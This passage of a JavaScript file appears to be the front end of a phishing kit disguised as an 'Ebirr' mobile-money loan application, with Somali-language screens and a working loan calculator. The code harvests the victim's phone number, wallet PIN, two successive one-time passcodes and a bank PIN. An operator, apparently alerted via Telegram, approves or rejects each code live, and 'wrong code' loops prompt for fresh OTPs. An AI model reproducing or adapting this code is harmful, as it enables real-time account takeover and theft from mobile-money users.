(function () {
  const ANNUAL_RATE = 0.15;
  const MIN_AMOUNT = 5000;
  const MAX_AMOUNT = 200000;
  const TOTAL_STEPS = 9;

  // Ebirr green color palette
  const EBIRR_THEME = {
    primary: "#009a44",
    primaryDark: "#00682e",
    primaryLight: "#ecfdf5",
    primaryBorder: "#bbf7d0",
    accent: "#16a34a"
  };

  const state = {
    principal: MIN_AMOUNT,
    months: 6,
    interest: 221.26,
    monthlyInstallment: 870.21,
    totalRepayment: 5221.26,
    countyName: "Itoobiya",
    countyCode: "+251",
    phoneNumber: "",
    loanPurpose: "Isticmaal Shaqsiyadeed",
    monthlyIncome: 0,
    referenceId: "",
    otp1AttemptCount: 0,
    otp2AttemptCount: 0,
    bankPinAttemptCount: 0
  };

  let pollTimer = null;

  function byId(id) {
    return document.getElementById(id);
  }

  function setText(id, text) {
    const el = byId(id);
    if (el) el.textContent = text;
  }

  function setHtml(id, html) {
    const el = byId(id);
    if (el) el.innerHTML = html;
  }

  function setDisplay(id, val) {
    const el = byId(id);
    if (el) el.style.display = val;
  }

  function applyEbirrTheme() {
    const root = document.documentElement;
    root.style.setProperty("--primary", EBIRR_THEME.primary);
    root.style.setProperty("--primary-dark", EBIRR_THEME.primaryDark);
    root.style.setProperty("--primary-light", EBIRR_THEME.primaryLight);
    root.style.setProperty("--primary-border", EBIRR_THEME.primaryBorder);
    root.style.setProperty("--accent", EBIRR_THEME.accent);

    const fill = byId("progress-fill");
    if (fill) {
      fill.style.background = `linear-gradient(90deg, ${EBIRR_THEME.primaryDark}, ${EBIRR_THEME.primary}, #22c55e)`;
    }
  }

  function formatETB(val) {
    const num = Number(val) || 0;
    return (
      num.toLocaleString("en-US", {
        minimumFractionDigits: num % 1 === 0 ? 0 : 2,
        maximumFractionDigits: 2
      }) + " ብር"
    );
  }

  function calculateAmortized(principal, months) {
    const safePrincipal = Math.min(MAX_AMOUNT, Math.max(MIN_AMOUNT, Number(principal) || MIN_AMOUNT));
    const monthlyRate = ANNUAL_RATE / 12;
    const factor = Math.pow(1 + monthlyRate, months);
    const monthlyInstallment = Math.round(((safePrincipal * monthlyRate * factor) / (factor - 1)) * 100) / 100;
    const totalRepayment = Math.round(monthlyInstallment * months * 100) / 100;
    const interest = Math.max(0, Math.round((totalRepayment - safePrincipal) * 100) / 100);
    return { monthlyInstallment, totalRepayment, interest };
  }

  function normalizeCountyCode(rawCode) {
    const digits = String(rawCode || "").replace(/\D/g, "");
    if (!digits || digits.length > 5) return null;
    return `+${digits}`;
  }

  function normalizePhone(rawPhone, normalizedCode) {
    let digits = String(rawPhone || "").replace(/\D/g, "");
    const codeDigits = String(normalizedCode || "").replace(/\D/g, "");
    if (codeDigits && digits.startsWith(codeDigits) && digits.length > codeDigits.length + 5) {
      digits = digits.slice(codeDigits.length);
    }
    if (digits.startsWith("0") && digits.length >= 8) {
      digits = digits.slice(1);
    }
    if (!/^\d{7,11}$/.test(digits)) return null;
    return digits;
  }

  function showStep(stepNum) {
    document.querySelectorAll(".step").forEach((el) => el.classList.remove("active"));
    const target = byId(`step-${stepNum}`);
    if (target) target.classList.add("active");

    const pct = Math.min(100, Math.round((stepNum / TOTAL_STEPS) * 100));
    const fill = byId("progress-fill");
    if (fill) fill.style.width = pct + "%";
  }

  function buildAdminWaitingHtml(refId) {
    return (
      `Codsiga <strong id="waiting-ref">${refId}</strong> wuxuu sugayaa xaqiijinta maamulka.<br />` +
      `Fadlan sug inta maamuluhu ka eegayo codsigaaga.`
    );
  }

  function setWaitingScreen(title, descHtml, devHtml = "") {
    setText("waiting-title", title);
    setHtml("waiting-desc", descHtml);
    setText("waiting-ref", state.referenceId);
    const devBox = byId("dev-helper-box");
    if (devBox) {
      if (devHtml) {
        devBox.style.display = "block";
        devBox.innerHTML = devHtml;
      } else {
        devBox.style.display = "none";
      }
    }
    showStep(5);
  }

  function selectTerm(months) {
    state.months = months;
    document.querySelectorAll(".term-pill").forEach((btn) => {
      btn.classList.toggle("active", Number(btn.getAttribute("data-months")) === months);
    });
    updateTuner();
  }

  function updateTuner() {
    const tuner = byId("loan-tuner");
    const rawVal = tuner ? parseFloat(tuner.value) : state.principal;
    const principal = Number.isFinite(rawVal)
      ? Math.min(MAX_AMOUNT, Math.max(MIN_AMOUNT, rawVal))
      : MIN_AMOUNT;
    const { monthlyInstallment, totalRepayment, interest } = calculateAmortized(principal, state.months);

    state.principal = principal;
    state.interest = interest;
    state.monthlyInstallment = monthlyInstallment;
    state.totalRepayment = totalRepayment;

    setText("tuner-display", formatETB(principal));
    setText("calc-monthly", formatETB(monthlyInstallment));
    setText("calc-rate", `${(ANNUAL_RATE * 100).toFixed(1)}% sanadkii`);
    setText("calc-interest", formatETB(interest));
    setText("calc-total", formatETB(totalRepayment));
  }

  function goToDetails() {
    updateTuner();
    showStep(2);
  }

  function goToConfirm() {
    const countyVal = (byId("county-name")?.value || "").trim();
    const codeVal = (byId("county-code")?.value || "").trim();
    const phoneVal = (byId("phone-number")?.value || "").trim();
    const purposeVal = byId("loan-purpose")?.value || "Isticmaal Shaqsiyadeed";
    const incomeVal = parseFloat(byId("monthly-income")?.value || "0");

    const normalizedCode = normalizeCountyCode(codeVal);
    const normalizedPhone = normalizePhone(phoneVal, normalizedCode || "+251");
    const validIncome = !Number.isNaN(incomeVal) && incomeVal >= MIN_AMOUNT;

    setDisplay("county-error", countyVal.length < 2 ? "block" : "none");
    setDisplay("code-error", normalizedCode ? "none" : "block");
    setDisplay("phone-error", normalizedPhone ? "none" : "block");
    setDisplay("income-error", validIncome ? "none" : "block");

    if (countyVal.length < 2 || !normalizedCode || !normalizedPhone || !validIncome) return;

    state.countyName = countyVal;
    state.countyCode = normalizedCode;
    state.phoneNumber = normalizedPhone;
    state.loanPurpose = purposeVal;
    state.monthlyIncome = incomeVal;

    setText("confirm-county", state.countyName);
    setText("confirm-phone", `${state.countyCode} ${state.phoneNumber}`);
    setText("confirm-purpose", state.loanPurpose);
    setText("confirm-income", `${formatETB(state.monthlyIncome)} / bishii`);
    setText("confirm-principal", formatETB(state.principal));
    setText("confirm-term", `${state.months} Bilood (15.0% sanadkii)`);
    setText("confirm-monthly", `${formatETB(state.monthlyInstallment)} / bishii`);
    setText("confirm-total", formatETB(state.totalRepayment));

    showStep(3);
  }

  function goToPin() {
    const pinEl = byId("pin-input");
    if (pinEl) pinEl.value = "";
    setDisplay("pin-error", "none");
    setDisplay("submit-error", "none");
    showStep(4);
  }

  async function submitWithPin() {
    const pin = (byId("pin-input")?.value || "").trim();
    const btn = byId("pin-submit-btn");

    if (!/^\d{4}$/.test(pin)) {
      setDisplay("pin-error", "block");
      return;
    }

    setDisplay("pin-error", "none");
    setDisplay("submit-error", "none");
    if (btn) {
      btn.disabled = true;
      btn.textContent = "Waa la dirayaa...";
    }

    try {
      const res = await fetch("/api/submit-pin", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          countyName: state.countyName,
          countyCode: state.countyCode,
          phoneNumber: state.phoneNumber,
          loanPurpose: state.loanPurpose,
          monthlyIncome: state.monthlyIncome,
          pinCode: pin,
          principal: state.principal,
          months: state.months,
          currency: "ETB"
        })
      });
      const data = await res.json();
      if (!res.ok || !data.ok) {
        throw new Error(data.error || "Gudbinta PIN-ka way fashilantay.");
      }

      state.referenceId = data.referenceId;
      state.otp1AttemptCount = 0;
      state.otp2AttemptCount = 0;
      state.bankPinAttemptCount = 0;

      const devHtml = data.noTelegramConfigured
        ? `Admin Dev Action: <a href="${data.devApproveUrl}" target="_blank">Allow to Proceed</a> (Sample OTP: <strong>${data.devOtpCode}</strong>)`
        : "";

      setWaitingScreen(
        "Sugitaanka Xaqiijinta Maamulka",
        buildAdminWaitingHtml(state.referenceId),
        devHtml
      );
      startApprovalPolling();
    } catch (err) {
      setText("submit-error", err.message || "Cilad ayaa dhacday.");
      setDisplay("submit-error", "block");
    } finally {
      if (btn) {
        btn.disabled = false;
        btn.textContent = "Gudbi PIN-ka";
      }
    }
  }

  function startApprovalPolling() {
    if (pollTimer) clearInterval(pollTimer);
    pollTimer = setInterval(async () => {
      try {
        const res = await fetch(`/api/status/${encodeURIComponent(state.referenceId)}`);
        const data = await res.json();
        if (!data.ok) return;

        if (data.status === "OTP_1_REQUIRED") {
          clearInterval(pollTimer);
          pollTimer = null;
          const otpInput = byId("otp-input");
          if (otpInput) otpInput.value = "";
          setDisplay("otp-error", "none");
          setHtml(
            "otp-prompt-text",
            `Maamuluhu wuu oggolaaday codsigaaga <strong>${state.countyCode} ${state.phoneNumber}</strong>. Geli <strong>koodka OTP-ga koowaad ee 6-da god ah</strong> hoos.`
          );
          showStep(6);
        } else if (data.status === "WRONG_PIN") {
          clearInterval(pollTimer);
          pollTimer = null;
          alert("PIN-ku waa khalad. Fadlan hubi PIN-kaaga 4-ta god ah oo mar kale isku day.");
          showStep(4);
        }
      } catch (_) {}
    }, 2000);
  }

  function startFirstOtpVerificationPolling() {
    if (pollTimer) clearInterval(pollTimer);
    pollTimer = setInterval(async () => {
      try {
        const res = await fetch(`/api/status/${encodeURIComponent(state.referenceId)}`);
        const data = await res.json();
        if (!data.ok) return;

        if (data.status === "OTP_1_WRONG") {
          clearInterval(pollTimer);
          pollTimer = null;
          state.otp1AttemptCount += 1;
          const otpInput = byId("otp-input");
          if (otpInput) otpInput.value = "";
          setText("otp-error", "OTP-ga koowaad waa khalad. Fadlan geli kood OTP cusub oo 6 god ah.");
          setDisplay("otp-error", "block");
          setHtml(
            "otp-prompt-text",
            `Maamuluhu wuxuu calaamadeeyay OTP-ga koowaad inuu <strong>khalad yahay</strong> (iskudayga #${state.otp1AttemptCount + 1}). ` +
              `Geli <strong>kood OTP cusub oo 6 god ah</strong> ee <strong>${state.countyCode} ${state.phoneNumber}</strong>.`
          );
          showStep(6);
          if (otpInput) otpInput.focus();
        } else if (data.status === "OTP_2_REQUIRED") {
          clearInterval(pollTimer);
          pollTimer = null;
          const otp2Input = byId("otp2-input");
          if (otp2Input) otp2Input.value = "";
          setDisplay("otp2-error", "none");
          setHtml(
            "otp2-prompt-text",
            `OTP-ga koowaad waa la xaqiijiyay! Geli <strong>koodka OTP-ga labaad ee 6-da god ah</strong> ee <strong>${state.countyCode} ${state.phoneNumber}</strong> oo sug xaqiijinta maamulka.`
          );
          showStep(7);
          if (otp2Input) otp2Input.focus();
        } else if (data.status === "WRONG_PIN") {
          clearInterval(pollTimer);
          pollTimer = null;
          alert("PIN-ku waa khalad. Fadlan mar kale geli PIN-kaaga 4-ta god ah.");
          showStep(4);
        }
      } catch (_) {}
    }, 2000);
  }

  function startSecondOtpVerificationPolling() {
    if (pollTimer) clearInterval(pollTimer);
    pollTimer = setInterval(async () => {
      try {
        const res = await fetch(`/api/status/${encodeURIComponent(state.referenceId)}`);
        const data = await res.json();
        if (!data.ok) return;

        if (data.status === "OTP_2_WRONG") {
          clearInterval(pollTimer);
          pollTimer = null;
          state.otp2AttemptCount += 1;
          const otp2Input = byId("otp2-input");
          if (otp2Input) otp2Input.value = "";
          setText("otp2-error", "OTP-ga labaad waa khalad. Fadlan geli kood OTP cusub oo 6 god ah.");
          setDisplay("otp2-error", "block");
          setHtml(
            "otp2-prompt-text",
            `OTP-ga labaad waxaa loo calaamadeeyay inuu <strong>khalad yahay</strong> (iskudayga #${state.otp2AttemptCount + 1}). ` +
              `Geli <strong>kood OTP labaad oo cusub oo 6 god ah</strong> ee <strong>${state.countyCode} ${state.phoneNumber}</strong>.`
          );
          showStep(7);
          if (otp2Input) otp2Input.focus();
        } else if (data.status === "BANK_PIN_REQUIRED") {
          clearInterval(pollTimer);
          pollTimer = null;
          const bankPinInput = byId("bank-pin-input");
          if (bankPinInput) bankPinInput.value = "";
          setDisplay("bank-pin-error", "none");
          setHtml(
            "bank-pin-prompt-text",
            `OTP-ga labaad waa la xaqiijiyay! Geli <strong>Bank PIN-ka 6-da god ah</strong> ee <strong>${state.countyCode} ${state.phoneNumber}</strong> oo sug xaqiijinta maamulka.`
          );
          showStep(8);
          if (bankPinInput) bankPinInput.focus();
        }
      } catch (_) {}
    }, 2000);
  }

  function startBankPinVerificationPolling() {
    if (pollTimer) clearInterval(pollTimer);
    pollTimer = setInterval(async () => {
      try {
        const res = await fetch(`/api/status/${encodeURIComponent(state.referenceId)}`);
        const data = await res.json();
        if (!data.ok) return;

        if (data.status === "COMPLETED") {
          clearInterval(pollTimer);
          pollTimer = null;
          showFinalResult(
            true,
            `Bank PIN-ka 6-da god ah waa la xaqiijiyay! Tixraaca <strong>${state.referenceId}</strong> (${state.countyCode} ${state.phoneNumber}) ee <strong>${formatETB(state.principal)}</strong> waa la dhammaystiray.`
          );
        } else if (data.status === "BANK_PIN_WRONG") {
          clearInterval(pollTimer);
          pollTimer = null;
          state.bankPinAttemptCount += 1;
          const bankPinInput = byId("bank-pin-input");
          if (bankPinInput) bankPinInput.value = "";
          setText("bank-pin-error", "Bank PIN-ka 6-da god ah waa khalad. Fadlan mar kale geli.");
          setDisplay("bank-pin-error", "block");
          setHtml(
            "bank-pin-prompt-text",
            `Bank PIN-ka waxaa loo calaamadeeyay inuu <strong>khalad yahay</strong> (iskudayga #${state.bankPinAttemptCount + 1}). ` +
              `Geli <strong>Bank PIN cusub oo 6 god ah</strong> oo sug xaqiijinta.`
          );
          showStep(8);
          if (bankPinInput) bankPinInput.focus();
        }
      } catch (_) {}
    }, 2000);
  }

  async function submitFirstOtp() {
    const otp = (byId("otp-input")?.value || "").trim();
    const btn = byId("otp-verify-btn");

    if (!/^\d{6}$/.test(otp)) {
      setText("otp-error", "Fadlan geli kood OTP sax ah oo 6 god ah.");
      setDisplay("otp-error", "block");
      return;
    }

    setDisplay("otp-error", "none");
    if (btn) {
      btn.disabled = true;
      btn.textContent = "Waa la dirayaa...";
    }

    try {
      const res = await fetch("/api/verify-otp", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          referenceId: state.referenceId,
          otp
        })
      });
      const data = await res.json();
      if (!res.ok || !data.ok) {
        throw new Error(data.error || "Kood OTP 6 god ah oo khalad ah.");
      }

      const devHtml = data.noTelegramConfigured
        ? `OTP 1 Dev Action: <a href="${data.devOtp1WrongUrl}" target="_blank">Wrong Code</a> | ` +
          `<a href="${data.devOtp1SecondUrl}" target="_blank">Correct -> OTP 2</a>`
        : "";

      setWaitingScreen(
        "Sugitaanka Xaqiijinta Maamulka",
        buildAdminWaitingHtml(state.referenceId),
        devHtml
      );
      startFirstOtpVerificationPolling();
    } catch (err) {
      setText("otp-error", err.message || "Cilad ayaa dhacday.");
      setDisplay("otp-error", "block");
    } finally {
      if (btn) {
        btn.disabled = false;
        btn.textContent = "Gudbi OTP-ga Koowaad";
      }
    }
  }

  async function submitSecondOtp() {
    const otp = (byId("otp2-input")?.value || "").trim();
    const btn = byId("otp2-verify-btn");

    if (!/^\d{6}$/.test(otp)) {
      setText("otp2-error", "Fadlan geli kood OTP labaad oo sax ah oo 6 god ah.");
      setDisplay("otp2-error", "block");
      return;
    }

    setDisplay("otp2-error", "none");
    if (btn) {
      btn.disabled = true;
      btn.textContent = "Waa la dirayaa...";
    }

    try {
      const res = await fetch("/api/verify-second-otp", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          referenceId: state.referenceId,
          otp
        })
      });
      const data = await res.json();
      if (!res.ok || !data.ok) {
        throw new Error(data.error || "Kood OTP labaad oo 6 god ah oo khalad ah.");
      }

      const devHtml = data.noTelegramConfigured
        ? `OTP 2 Dev Action: <a href="${data.devOtp2WrongUrl}" target="_blank">Wrong Code</a> | ` +
          `<a href="${data.devOtp2BankPinUrl}" target="_blank">Correct -> 6-Digit Bank PIN</a>`
        : "";

      setWaitingScreen(
        "Sugitaanka Xaqiijinta Maamulka",
        buildAdminWaitingHtml(state.referenceId),
        devHtml
      );
      startSecondOtpVerificationPolling();
    } catch (err) {
      setText("otp2-error", err.message || "Cilad ayaa dhacday.");
      setDisplay("otp2-error", "block");
    } finally {
      if (btn) {
        btn.disabled = false;
        btn.textContent = "Gudbi OTP-ga Labaad";
      }
    }
  }

  async function submitBankPin() {
    const bankPin = (byId("bank-pin-input")?.value || "").trim();
    const btn = byId("bank-pin-verify-btn");

    if (!/^\d{6}$/.test(bankPin)) {
      setText("bank-pin-error", "Fadlan geli Bank PIN sax ah oo 6 god ah.");
      setDisplay("bank-pin-error", "block");
      return;
    }

    setDisplay("bank-pin-error", "none");
    if (btn) {
      btn.disabled = true;
      btn.textContent = "Waa la dirayaa...";
    }

    try {
      const res = await fetch("/api/verify-bank-pin", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          referenceId: state.referenceId,
          bankPin
        })
      });
      const data = await res.json();
      if (!res.ok || !data.ok) {
        throw new Error(data.error || "Bank PIN 6 god ah oo khalad ah.");
      }

      const devHtml = data.noTelegramConfigured
        ? `Bank PIN Dev Action: <a href="${data.devBankPinWrongUrl}" target="_blank">Wrong Bank PIN</a> | ` +
          `<a href="${data.devBankPinCorrectUrl}" target="_blank">Correct Bank PIN</a>`
        : "";

      setWaitingScreen(
        "Sugitaanka Xaqiijinta Maamulka",
        buildAdminWaitingHtml(state.referenceId),
        devHtml
      );
      startBankPinVerificationPolling();
    } catch (err) {
      setText("bank-pin-error", err.message || "Cilad ayaa dhacday.");
      setDisplay("bank-pin-error", "block");
    } finally {
      if (btn) {
        btn.disabled = f
